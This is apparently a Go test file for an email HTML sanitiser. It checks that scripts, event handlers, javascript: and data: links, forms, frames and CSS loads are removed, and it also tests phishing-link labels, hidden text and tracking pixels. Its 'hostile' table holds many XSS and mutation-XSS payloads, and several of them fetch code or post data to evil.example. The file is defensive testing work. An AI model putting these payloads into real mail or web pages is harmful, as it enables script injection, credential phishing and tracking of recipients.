package gmail

import (
	"context"
	"regexp"
	"slices"
	"strings"
	"testing"

	"golang.org/x/net/html"
	"golang.org/x/net/html/atom"
)

func renderHTML(t *testing.T, page string) Content {
	t.Helper()
	out, _ := Render(context.Background(), page, map[string]string{"logo@x": "2"})
	if bad := unsafeParts(out.HTML); len(bad) > 0 {
		t.Errorf("%.200s\n%s\ngot through: %v", page, cut(out.HTML, 1500), bad)
	}
	// Written out and read again it has to be the same page, or a browser could see another one than was checked.
	doc, err := html.ParseFragment(strings.NewReader(out.HTML), &html.Node{Type: html.ElementNode, Data: "div", DataAtom: atom.Div})
	if err != nil {
		t.Fatal(err)
	}
	var again strings.Builder
	for _, n := range doc {
		if err := html.Render(&again, n); err != nil {
			t.Fatal(err)
		}
	}
	if bad := unsafeParts(again.String()); len(bad) > 0 {
		t.Errorf("%.200s\nsecond reading: %v", page, bad)
	}
	return out
}

var (
	outStyle = regexp.MustCompile(`(?i)url|import|expression|behaviou?r|binding|position|[\\@]|\d(?:vw|vh|vmin|vmax)|z-index|transform|content\s*:|filter|animation|cursor|javascript|calc|var\(`)
	outAttrs = set("align valign dir type nowrap start value scope width height border cellpadding cellspacing colspan rowspan hspace vspace size face lang open reversed id alt href class style data-cc-stand-picture data-cc-stand-ground data-cc-stand-says data-cc-stand-quote")
)

// unsafeParts names what no page may hold, whatever came in.
func unsafeParts(page string) (bad []string) {
	z := html.NewTokenizer(strings.NewReader(page))
	for {
		switch z.Next() {
		case html.ErrorToken:
			return
		case html.CommentToken, html.DoctypeToken:
			bad = append(bad, "a comment or doctype")
		case html.StartTagToken, html.SelfClosingTagToken:
			tag := z.Token()
			if tag.Data == "style" {
				z.Next()
				css := string(z.Text())
				if outStyle.MatchString(regexp.MustCompile(`@media[^{]*|!important|var\(--cc-stand-line\)`).ReplaceAllString(css, "")) || strings.Contains(css, "<") {
					bad = append(bad, "sheet "+css)
				}
				continue
			}
			quote := tag.Data == "details" && len(tag.Attr) > 0 && tag.Attr[0].Key == "data-cc-stand-quote"
			if !kept[tag.Data] && !quote && tag.Data != "summary" {
				bad = append(bad, "<"+tag.Data+">")
			}
			for _, a := range tag.Attr {
				switch {
				case !outAttrs[a.Key]:
					bad = append(bad, tag.Data+" "+a.Key)
				case a.Key == "href" && !regexp.MustCompile(`^(?:https?://[^/@]+(?:[/?#]|$)|mailto:|#)`).MatchString(a.Val):
					bad = append(bad, "href "+a.Val)
				case a.Key == "style" && outStyle.MatchString(strings.NewReplacer("!important", "", "var(--cc-stand-line)", "").Replace(a.Val)):
					bad = append(bad, "style "+a.Val)
				}
			}
		}
	}
}

// Each of these tries to run, load, send, cover or pretend something.
var hostile = []struct{ name, page, gone, stays string }{
	{"script", `a<script>boom()</script>b<script src="https://evil.example/x.js"></script>`, "boom|evil", "ab"},
	{"script split by another", `<scr<script>ipt>boom()</scr</script>ipt>`, "<scr", ""},
	{"event handlers", `<img src="https://a.example/1.png" onerror="boom()"><p onclick=boom() OnMouseOver='boom()'>x</p><body onload=boom()>`, "boom", "x"},
	{"handler after a slash", `<img/src="https://a.example/1.png"/onerror=boom()>`, "boom", "data-cc-stand-picture"},
	{"javascript link", `<a href="javascript:boom()">x</a><a href="JaVaScRiPt:boom()">y</a>`, "boom|(?i)script", "x"},
	{"javascript link in pieces", "<a href=\"java\nscript:boom()\">x</a><a href=\" &#1; javascript&colon;boom()\">y</a><a href=\"jav&#x09;ascript:boom()\">z</a>", "boom", "x"},
	{"data and vbscript links", `<a href="data:text/html,<script>boom()</script>">x</a><a href="vbscript:boom">y</a><a href="blob:https://a.example/1">z</a><a href="file:///etc/passwd">f</a><a href="tauri://localhost/">t</a>`, "boom|blob|file:|tauri|href", "x"},
	{"meta refresh", `<meta http-equiv="refresh" content="0;url=https://evil.example/">hi`, "evil|refresh", "hi"},
	{"base", `<base href="https://evil.example/"><a href="/x">x</a>`, "evil|href", "x"},
	{"form", `<form action="https://evil.example/post" method="post"><input name="p" value="secret"><button formaction="https://evil.example/b">Sign in</button></form>`, "evil|<form|<input|<button|secret", "Sign in"},
	{"fields that look like the app", `<textarea>Password</textarea><select><option>one</select><input type=image src=https://evil.example/i>`, "evil|<select|<textarea", ""},
	{"frames", `<iframe src="https://evil.example"></iframe><iframe srcdoc="<script>boom()</script>"></iframe><frameset><frame src="https://evil.example"></frameset>`, "evil|boom|frame", ""},
	{"object and embed", `<object data="https://evil.example/x.swf"><param name=a value=b></object><embed src="https://evil.example/y">`, "evil", ""},
	{"svg", `<svg onload=boom()><script>boom()</script><a xlink:href="javascript:boom()"><text>x</text></a><use href="https://evil.example#x"/></svg>z`, "boom|evil|svg", "z"},
	{"math", `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=boom()&gt;">`, "math|onerror=", ""},
	{"noscript changes with scripts", `<noscript><p title="</noscript><img src=x onerror=boom()>"></noscript>`, "boom", ""},
	{"template", `<template><img src=x onerror=boom()></template>k`, "boom|template", "k"},
	{"title and comment tricks", `<title><a href="</title><img src=x onerror=boom()>"></title><!--><img src=x onerror=boom()>--><![CDATA[<img src=x onerror=boom()>]]>q`, "boom\\(\\)\"|onerror=\"", "q"},
	{"attribute that ends a tag", `<p title="&quot;&gt;<script>boom()</script>" alt='"><img onerror=boom()>'>x</p>`, "boom", "x"},
	{"style sheets from outside", `<style>@import "https://evil.example/a.css";@import url(//evil.example/b.css);p{color:#111}</style><link rel=stylesheet href="https://evil.example/c.css"><p>x</p>`, "evil|@import", "x"},
	{"font from outside", `<style>@font-face{font-family:E;src:url(https://evil.example/f.woff2)} p{font-family:E}</style><p>x</p>`, "evil|font-face", "x"},
	{"address in a style", `<div style="background:url(https://evil.example/1);list-style:url('https://evil.example/2');border-image:url(https://evil.example/3) 1;cursor:url(https://evil.example/4),auto">x</div><style>div{background-image:url(https://evil.example/5)}</style>`, "evil", "x"},
	{"escaped style", `<div style="b\61 ckground-image:\75rl(https://evil.example/1);color:\72 ed">x</div>`, "evil|\\\\", "x"},
	{"style that runs", `<div style="width:expression(boom());behavior:url(#x);-moz-binding:url(https://evil.example/x)">x</div>`, "boom|evil|behavior|binding", "x"},
	{"cover the app", `<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background:#fff">Sign in again</div>`, "fixed|vw|vh|z-index", "Sign in again"},
	{"escape by sheet", `<style>#x{position:absolute;top:-500px} body{position:fixed}</style><div id=x>x</div><p>y</p>`, "position|-500", "y"},
	{"escape by margin and transform", `<div style="margin-top:-99999px;transform:translate(-500px,-500px) scale(9);width:99999px;height:9999999px">x</div>`, "99999|transform", "x"},
	{"style that closes its element", `<style>p{color:red}</style><style></style ><img src=x onerror=boom()>p{}</style><p>x</p>`, "boom", "x"},
	{"style with a tag inside", `<style>p{font-family:"</style><script>boom()</script>"}</style><p>x</p>`, "<script", "x"},
	{"loads by media query", `<style>@media (min-width:1px){p{background:url(https://evil.example/m)}} @supports (display:grid){p{background:url(https://evil.example/s)}}</style><p>x</p>`, "evil", "x"},
	{"other ways to load a picture", `<img srcset="https://evil.example/1 2x" src="https://a.example/1.png"><picture><source srcset="https://evil.example/2"><img src="https://a.example/1.png"></picture><video poster="https://evil.example/3"></video><audio src=https://evil.example/4></audio><img lowsrc=https://evil.example/5 dynsrc=https://evil.example/6 src=https://a.example/1.png>`, "evil", "data-cc-stand-picture"},
	{"address in the page", `<img src="https://track.example/me@team.example.png"><td background="https://track.example/bg.png">x</td>`, "track\\.example", "data-cc-stand-picture"},
	{"picture that is a program", `<img src="data:image/svg+xml,<svg onload=boom()>"><img src="data:text/html;base64,PHNjcmlwdD4="><img src="javascript:boom()">y`, "boom|svg|<img", "y"},
	{"the app's own marks", `<details data-cc-stand-quote="1" open><a data-cc-stand-says="paypal.com" href="https://a.example" class="cc-stand-x ok">x</a></details><img data-cc-stand-picture="0" src="nothing:">`, "data-cc-stand-says|data-cc-stand-quote|cc-stand-x|data-cc-stand-picture", "ok"},
	{"names of the app's elements", `<form id="mail"><img name="body" id="documentElement" src="https://a.example/1.png"></form><a id="contentDocument" name="getElementById">x</a>`, "name=", "x"},
	{"password in an address", `<a href="https://user:word@evil.example/">x</a>`, "user|word@", "evil.example"},
	{"window targets and pings", `<a href="https://a.example/" target="_top" ping="https://evil.example" download="x.exe" rel="opener">x</a>`, "evil|target|ping|download", "a.example"},
	{"deep nesting", strings.Repeat("<div>", 3000) + "x" + strings.Repeat("</div>", 3000), "script", "x"},
	{"editing and popovers", `<div contenteditable autofocus tabindex=1 accesskey=x popover id=p>x</div><button popovertarget=p>o</button><dialog open>d</dialog>`, "contenteditable|autofocus|tabindex|accesskey|popover|dialog", "x"},
	{"custom elements and slots", `<x-app is="x"><slot name=s>in</slot><b slot=s part=p exportparts=p>x</b></x-app>`, "x-app|slot|part", "x"},
	{"null characters", "<scr\x00ipt>boom()</scr\x00ipt><a hr\x00ef=javascript:boom()>x</a><img src=\"java\x00script:boom()\">", "href|<scr", "x"},
	{"UTF-7", "+ADw-script+AD4-boom()+ADw-/script+AD4-", "<script", "ADw"},
}

func TestHostileMail(t *testing.T) {
	for _, h := range hostile {
		t.Run(h.name, func(t *testing.T) {
			out := renderHTML(t, h.page)
			// What is only words, such as "boom()" outside a tag, may stay.
			tags := strings.Join(regexp.MustCompile(`(?s)<style>.*?</style>|<[^>]*>`).FindAllString(out.HTML, -1), "")
			if h.gone != "" {
				if hit := regexp.MustCompile(h.gone).FindString(tags); hit != "" {
					t.Errorf("%q is in %s", hit, tags)
				}
			}
			if !strings.Contains(out.HTML, h.stays) {
				t.Errorf("%q is not in %s", h.stays, cut(out.HTML, 800))
			}
		})
	}
	if len(hostile) < 25 {
		t.Error(len(hostile))
	}
}

func TestLinksSayWhereTheyGo(t *testing.T) {
	for page, want := range map[string]string{
		`<a href="https://evil.example/">https://www.paypal.com/signin</a>`:                 `href="https://evil.example/"\s.*data-cc-stand-says|data-cc-stand-says="www.paypal.com"|data-cc-stand-says="paypal.com"`,
		`<a href="https://click.shop.example/r?u=1">www.shop.example</a>`:                   "",
		`<a href="https://evil.example/"><b>PayPal</b>.com</a>`:                             `data-cc-stand-says="paypal.com"`,
		`<a href="https://evil.example/">Read the story</a>`:                                "",
		`<a href="https://evil.example/">report.pdf</a>`:                                    "",
		`<a href="mailto:thief@evil.example">help@paypal.com</a>`:                           `data-cc-stand-says="help@paypal.com"`,
		`<a href="https://evil.example/"><span style="display:none">x</span>paypal.com</a>`: `data-cc-stand-says="paypal.com"`,
		`<a href="https://paypal.com@evil.example/">https://paypal.com</a>`:                 `data-cc-stand-says`,
	} {
		out := renderHTML(t, page).HTML
		if want == "" && strings.Contains(out, "data-cc-stand-says") || want != "" && !regexp.MustCompile(want).MatchString(out) {
			t.Errorf("%s\n%s", page, out)
		}
	}
	// A name in letters that look like others is shown as what it is.
	if out := renderHTML(t, `<a href="https://pаypal.com/">x</a>`).HTML; !strings.Contains(out, "https://xn--pypal-4ve.com/") {
		t.Error(out)
	}
}

// None of the ways to hide words may bring them to Stand, whatever the page
// shows elsewhere.
func TestHiddenWordsStayOut(t *testing.T) {
	for name, page := range map[string]string{
		"white":           `<p style="color:#fff">SECRET</p>`,
		"nearly white":    `<p style="color:rgb(253, 254, 253)">SECRET</p>`,
		"by attribute":    `<font color="white">SECRET</font>`,
		"dark on dark":    `<table bgcolor="#101010"><tr><td style="color:#111">SECRET</td></tr></table>`,
		"transparent":     `<p style="color:rgba(0,0,0,0.01)">SECRET</p>`,
		"no size":         `<p style="font-size:0">SECRET</p>`,
		"one pixel":       `<p style="font-size:1px">SECRET</p>`,
		"size inherited":  `<div style="font-size:0px"><b>SECRET</b></div>`,
		"share of size":   `<p style="font-size:1%">SECRET</p>`,
		"shorthand":       `<p style="font:0/0 a">SECRET</p>`,
		"display":         `<div style="display:none"><p>SECRET</p></div>`,
		"hidden":          `<p hidden>SECRET</p>`,
		"by sheet":        `<style>.a .b{display:none}</style><div class=a><i class=b>SECRET</i></div>`,
		"important":       `<style>.q{display:none!important}</style><p class=q style="display:block">SECRET</p>`,
		"visibility":      `<p style="visibility:hidden">SECRET</p>`,
		"see-through":     `<p style="opacity:0">SECRET</p>`,
		"nearly so":       `<p style="opacity:.02">SECRET</p>`,
		"no height":       `<div style="max-height:0;overflow:hidden">SECRET</div>`,
		"far left":        `<p style="position:absolute;left:-10000px">SECRET</p>`,
		"indented away":   `<p style="text-indent:-9999px">SECRET</p>`,
		"clipped":         `<p style="position:absolute;clip:rect(0,0,0,0)">SECRET</p>`,
		"outlook only":    `<p style="mso-hide:all">SECRET</p>`,
		"comment":         `<!--[if mso]><p>SECRET</p><![endif]-->`,
		"title":           `<title>SECRET</title>`,
		"picture's words": `<img src="https://a.example/1.png" width=600 height=400 alt="SECRET" style="display:none">`,
		"field":           `<input value="SECRET"><textarea>SECRET</textarea>`,
		"noscript":        `<script>SECRET</script><noscript style="display:none">SECRET</noscript>`,
		"scaled away":     `<p style="transform:scale(0)">SECRET</p>`,
	} {
		out := renderHTML(t, "<p>Hello there</p>"+page)
		seen, _, _ := visibleText("<p>Hello there</p>" + page)
		if strings.Contains(out.Seen+seen, "SECRET") || !strings.Contains(seen, "Hello there") {
			t.Errorf("%s: %q %q", name, out.Seen, seen)
		}
	}
	// Words one can read stay, whatever is around them.
	for _, page := range []string{
		`<div style="background:#000"><p style="color:#fff">SEEN</p></div>`, `<div style="font-size:0"><span style="font-size:14px">SEEN</span></div>`,
		`<div style="visibility:hidden"><p style="visibility:visible">SEEN</p></div>`, `<style>@media (max-width:480px){p{display:none!important}}</style><p>SEEN</p>`,
		`<p style="color:#999">SEEN</p>`, `<style>p{display:none}p{display:block}</style><p>SEEN</p>`,
	} {
		if seen, _, _ := visibleText(page); seen != "SEEN" {
			t.Errorf("%s: %q", page, seen)
		}
	}
}

func TestTextHasTheLinesOfThePage(t *testing.T) {
	for page, want := range map[string]string{
		`<div><span>Kick-off</span><p><b>When</b><br>Monday</p></div>`: "Kick-off\nWhen\nMonday",
		`One<ul><li>a<li>b</ul>two`:                                    "One\n• a\n• b\n\ntwo",
		`<table><tr><td>Total</td><td>$ 2</td></tr></table>`:           "Total $ 2",
		`<p>a</p><p>b</p>`:                                             "a\nb",
	} {
		if text, _, _ := visibleText(page); text != want {
			t.Errorf("%s: %q", page, text)
		}
	}
}

func TestTrackersAreCounted(t *testing.T) {
	out := renderHTML(t, `<img src="https://a.example/1.gif" width=1 height=1><img src="https://a.example/2.gif" style="width:1px;height:1px"><img src="https://b.example/wf/open?upn=1">
		<img src="https://mailtrack.io/trace/x.png" width=300><img src="https://a.example/hidden.png" style="display:none"><img src="https://a.example/hero.png" width=600 height=1><img src="https://a.example/hero.png"><img src="cid:logo@x">`)
	if out.Trackers != 5 || out.Remote != 1 || len(out.Pictures) != 2 || out.Pictures[0].URL != "https://a.example/hero.png" || out.Pictures[1].Part != "2" {
		t.Errorf("%+v", out)
	}
}

func TestSheetOrTheme(t *testing.T) {
	for page, sheet := range map[string]bool{
		`<div dir="ltr">Hi <b>there</b><br><a href="https://a.example" style="color:#1155cc">x</a></div>`: false,
		`<p style="color:#000;background:white">x</p>`:                                                    false,
		`<p style="color:rgb(68,68,68)">x</p>`:                                                            false,
		`<p style="color:#c00">x</p>`:                                                                     true,
		`<body bgcolor="#eef1f6"><p>x</p>`:                                                                true,
		`<style>.b{background-color:#2563eb;color:#fff}</style><a class=b href="https://a.example">x</a>`: true,
		`<table border=1><tr><td>x</td></tr></table>`:                                                     true,
		`<div style="border-left:1px solid #ccc">x</div>`:                                                 false,
	} {
		out := renderHTML(t, page)
		if out.Sheet != sheet {
			t.Errorf("%s: %v", page, out.Sheet)
		}
		if !sheet && regexp.MustCompile(`(?:^|[;"])(?:background-)?color:|#\w{3}|rgb|white`).MatchString(out.HTML) {
			t.Errorf("colours left in %s", out.HTML)
		}
	}
}

func TestFoldsHistory(t *testing.T) {
	for name, c := range map[string]struct {
		page string
		open bool
		fold bool
	}{
		"gmail":   {`<div>New</div><div class="gmail_quote"><div class="gmail_attr">On Fri, Dec 4, 2026 at 6:02 PM A &lt;a@b.example&gt; wrote:</div><blockquote class="gmail_quote">OLD</blockquote></div>`, false, true},
		"yahoo":   {`<div>New</div><div class="yahoo_quoted"><div>OLD</div></div>`, false, true},
		"outlook": {`<div>New</div><div id="appendonsend"></div><hr><div id="divRplyFwdMsg"><b>From:</b> A<br><b>Sent:</b> Monday<br><b>To:</b> B<br><b>Subject:</b> C</div><div>OLD</div>`, false, true},
		"bare":    {`<p>New</p><p><b>Von:</b> A &lt;a@b.example&gt;<br><b>Gesendet:</b> Montag, 7. Dezember 2026<br><b>An:</b> B<br><b>Betreff:</b> C</p><p>OLD</p>`, false, true},
		"forward": {`<div>See below</div><div class="gmail_quote"><div class="gmail_attr">---------- Forwarded message ---------<br>From: A</div>OLD</div>`, true, true},
		"all old": {`<div class="gmail_quote">OLD</div>`, false, false},
		"a quote": {`<p>As the poet says:</p><blockquote>OLD</blockquote><p>Nice.</p>`, false, false},
		"thunder": {`<div class="moz-cite-prefix">Am 04.12.26 um 18:02 schrieb A:</div><blockquote type="cite">OLD</blockquote><p>New, below</p>`, false, false},
	} {
		out := renderHTML(t, c.page)
		fold := strings.Contains(out.HTML, "data-cc-stand-quote")
		old := c.fold || name == "thunder" // In its place, and still not what was written now.
		if fold != c.fold || strings.Contains(out.HTML, "data-cc-stand-quote=\"1\" open") != c.open || !strings.Contains(out.HTML, "OLD") || strings.Contains(out.Seen, "OLD") == old {
			t.Errorf("%s: %q\n%s", name, out.Seen, out.HTML)
		}
	}
}

func TestSplitsPlainMail(t *testing.T) {
	for plain, want := range map[string][2]string{
		"New\n\nOn Mon, Nov 4, 2026 at 10:00 AM A <a@b.example> wrote:\n> Old\n>\n> More":        {"New", "On Mon, Nov 4, 2026 at 10:00 AM A <a@b.example> wrote:\n> Old\n>\n> More"},
		"Hi,\n\n> Is it red?\nYes.\n\n> Is it big?\nNo.\n":                                       {"Hi,\n\n> Is it red?\nYes.\n\n> Is it big?\nNo.", ""},
		"Hi,\nOn Mon, Nov 4, 2026 at 10:00 AM A <a@b.example> wrote:\n> Is it red?\nYes.\n> Bye": {"Hi,\nOn Mon, Nov 4, 2026 at 10:00 AM A <a@b.example> wrote:\n> Is it red?\nYes.", "> Bye"},
		"New\n> Old\n\n": {"New", "> Old"}, "> Only old": {"> Only old", ""}, "": {"", ""},
	} {
		if text, quoted := Split(plain); text != want[0] || quoted != want[1] {
			t.Errorf("%q: %q %q", plain, text, quoted)
		}
	}
}

func TestBigMailIsCut(t *testing.T) {
	row := `<tr><td style="padding:4px;border:1px solid #ccc">Line of a long report</td><td align="right">1234</td></tr>`
	big := "<table>" + strings.Repeat(row, 5<<20/len(row)) + "</table>"
	out := renderHTML(t, big)
	if !out.Truncated || !strings.Contains(out.Seen, "Line of a long report") || !strings.HasSuffix(out.HTML, "</table></div>") {
		t.Error(out.Truncated, len(out.HTML))
	}
	one := renderHTML(t, "<table>"+strings.Repeat(row, 9000)+"</table>")
	if one.Truncated || strings.Count(one.Seen, "Line of a long report") != 9000 || len(one.HTML) < 1<<20 {
		t.Error(one.Truncated, len(one.HTML))
	}
	if !slices.Equal(unsafeParts(one.HTML), nil) {
		t.Error("unsafe")
	}
}

// visibleText is the text of a page that a reader sees, the history apart.
func visibleText(page string) (text, quoted string, ok bool) {
	r, ok := readPage(context.Background(), page, nil, nil)
	if !ok {
		return "", "", false
	}
	return r.out.Seen, r.out.Quoted, true
}
